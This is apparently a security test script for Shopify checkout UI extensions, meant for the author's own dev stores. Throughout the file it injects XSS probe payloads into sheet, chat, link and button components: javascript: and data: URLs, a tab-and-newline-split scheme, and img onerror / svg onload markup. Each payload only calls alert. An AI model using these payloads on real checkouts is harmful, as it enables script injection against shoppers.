// Shopify checkout UI extension test, own dev stores only (intent 8368): sheet and chat
(function(){
 var st=''; try{ throw new Error('x'); }catch(e){ st=String(e.stack); }
 var m=/[?&]p=([a-z]+)/i.exec(st), P=m?m[1]:'none';
 var J='javascript:alert(document.domain)';
 var V={https:'https://example.com/zqok',js:J,tab:'\tjava\nscript:alert(document.domain)',data:'data:text/html,<script>alert(1)</scr'+'ipt>'};
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>';
 function el(t,a,k){ var e=document.createElement(t); for(var i in a||{}) e.setAttribute(i,a[i]); (k||[]).forEach(function(c){ e.appendChild(typeof c==='string'?document.createTextNode(c):c); }); return e; }
 function nw(){ var b=document.body;
  if(P==='chat') return b.appendChild(el('s-chat',{id:'zqchat',accessibilitylabel:H,src:J,srcdoc:H,inlinesize:'200px',blocksize:'70px'}));
  var r=[]; for(var k in V){ r.push(el('s-link',{href:V[k]},['L '+k])); r.push(el('s-button',{href:V[k]},['B '+k])); } r.push(el('s-text',{},[H]));
  b.appendChild(el('s-button',{commandfor:'zqs',command:'--show'},['Open sheet'])); b.appendChild(el('s-sheet',{id:'zqs',heading:H,accessibilitylabel:H,src:J,srcdoc:H},r)); }
 function old(c){ var id=10; function T(s){ return {id:String(id++),kind:2,text:s}; } function N(t,p,k){ return {id:String(id++),kind:1,type:t,props:p||{},children:k||[]}; }
  var L=[]; for(var k in V){ L.push(N('Link',{to:V[k]},[T('L '+k)])); L.push(N('Button',{to:V[k]},[T('B '+k)])); } L.push(N('Text',{},[T(H)]));
  c.channel(0,[N('Button',{overlay:{id:String(id++),kind:3,children:[N('Sheet',{id:'zqo',heading:H,accessibilityLabel:H},L)]}},[T('Open old Sheet')])]); }
 ['purchase.checkout.block.render','purchase.checkout.chat.render'].forEach(function(t){ shopify.extend(t,function(a){ return P==='osheet'?old(a):nw(); }); });
})();